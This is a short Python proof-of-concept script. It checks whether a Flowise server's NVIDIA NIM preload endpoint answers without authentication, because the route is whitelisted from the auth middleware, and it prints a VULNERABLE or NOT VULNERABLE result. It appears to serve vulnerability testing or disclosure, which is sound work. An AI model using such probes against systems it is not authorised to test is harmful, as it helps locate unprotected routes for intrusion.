import os
import sys

import requests

BASE = os.environ.get("FLOWISE_BASE", "http://127.0.0.1:3000").rstrip("/")

# /api/v1/nvidia-nim is in WHITELIST_URLS, so the route has no auth middleware.
# The NIM manager is not usable in this container, so the handler fails with
# 500; the point is that it is reached at all instead of returning 401/403.
r = requests.get(f"{BASE}/api/v1/nvidia-nim/preload", timeout=30)

if r.status_code in (401, 403):
    print("NOT VULNERABLE: request rejected by auth:", r.status_code)
    sys.exit(1)

print("VULNERABLE (reachability): NVIDIA NIM route reached without authentication")
print("  status:", r.status_code)
print("  body:", r.text[:200])
